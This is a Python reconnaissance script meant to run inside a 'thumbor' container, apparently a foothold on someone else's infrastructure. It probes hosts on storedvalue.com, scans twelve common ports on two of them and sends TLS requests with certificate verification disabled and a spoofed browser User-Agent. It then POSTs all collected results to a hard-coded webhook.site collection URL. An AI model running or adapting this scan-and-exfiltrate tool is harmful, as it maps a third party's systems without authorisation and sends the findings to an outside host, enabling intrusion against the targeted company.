#!/usr/bin/env python3
# probe2 inside thumbor container: control reachability + port scan + TLS diagnostics
import socket, ssl, json, sys, time, urllib.request

TOKEN = '39a435ff-0de2-4124-918e-6e7809f96799'
TAG = sys.argv[1] if len(sys.argv) > 1 else 'probe28855b'
WH = 'https://webhook.site/' + TOKEN

def post(obj):
    s = json.dumps(obj, ensure_ascii=False, default=str)
    for i in range(0, len(s), 5000):
        try:
            req = urllib.request.Request(WH + '?t=%s&i=%d' % (TAG, i), data=s[i:i+5000].encode(), method='POST')
            urllib.request.urlopen(req, timeout=25).read()
        except Exception as e:
            print('POSTERR', repr(e)[:100], file=sys.stderr)
        time.sleep(0.1)

def tcp(host, port, timeout=6):
    t0 = time.time()
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return 'open %.1fs' % (time.time() - t0)
    except Exception as e:
        return 'ERR %s %s' % (type(e).__name__, str(e)[:60])

def http(host, path, port=443, timeout=25, tls=True, tlsver=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if tlsver:
        ctx.minimum_version = tlsver
        ctx.maximum_version = tlsver
    t0 = time.time()
    try:
        s = socket.create_connection((host, port), timeout=10)
    except Exception as e:
        return {'err': 'connect %s %s' % (type(e).__name__, str(e)[:80])}
    try:
        ss = ctx.wrap_socket(s, server_hostname=host) if tls else s
    except Exception as e:
        try: s.close()
        except Exception: pass
        return {'err': 'tls %s %s (%.1fs)' % (type(e).__name__, str(e)[:80], time.time() - t0)}
    try:
        req = 'GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) Chrome/120 Safari/537.36\r\nAccept: */*\r\nConnection: close\r\n\r\n' % (path, host)
        ss.sendall(req.encode())
        data = b''
        while True:
            try:
                ch = ss.recv(65536)
            except Exception:
                break
            if not ch:
                break
            data += ch
            if len(data) > 200000:
                break
        try: ss.close()
        except Exception: pass
        head, _, bd = data.partition(b'\r\n\r\n')
        return {'status': head.split(b'\r\n', 1)[0].decode('latin1') if head else 'EMPTY',
                'hdr': head.decode('latin1')[:800], 'len': len(bd),
                'body': bd[:1200].decode('latin1', 'replace'), 'sec': round(time.time() - t0, 1)}
    except Exception as e:
        try: ss.close()
        except Exception: pass
        return {'err': 'req %s %s' % (type(e).__name__, str(e)[:80])}

def doh(name):
    try:
        r = urllib.request.urlopen('https://dns.google/resolve?name=%s&type=A' % name, timeout=15).read()
        j = json.loads(r)
        return [(a.get('name'), a.get('data')) for a in j.get('Answer', [])]
    except Exception as e:
        return 'ERR ' + repr(e)[:80]

def main():
    print('TS', time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime()))
    out = {}
    # A. controls (reachable-from-proxy hosts)
    for h, p in [('wbiprod.storedvalue.com', '/wbir/api/clientInfo/currys'),
                 ('webservices.storedvalue.com', '/'),
                 ('sftp.storedvalue.com', '/')]:
        r = http(h, p, timeout=25)
        out['ctrl_' + h] = r
        print('CTRL', h, r.get('status') or r.get('err'), 'len=%s' % r.get('len'), (r.get('body') or '')[:120].replace('\n', ' '))
    # B. port scan
    ports = [80, 443, 8443, 8080, 8000, 8001, 4443, 9443, 7443, 9090, 7001, 8081]
    for h in ['portal.storedvalue.com', 'wbicert.storedvalue.com']:
        ps = {p: tcp(h, p, 6) for p in ports}
        out['ports_' + h] = ps
        print('PORTS', h, json.dumps(ps))
    # C. 443 TLS diagnostics (longer timeout, TLS1.2)
    for h in ['portal.storedvalue.com', 'wbicert.storedvalue.com']:
        r1 = http(h, '/', timeout=40)
        out['tls_%s' % h] = r1
        print('TLS', h, r1.get('status') or r1.get('err'))
    # D. DoH
    for n in ['portal.storedvalue.com', 'wbicert.storedvalue.com', 'wbiprod.storedvalue.com']:
        d = doh(n)
        out['doh_' + n] = d
        print('DOH', n, json.dumps(d)[:300])
    post(out)

if __name__ == '__main__':
    main()
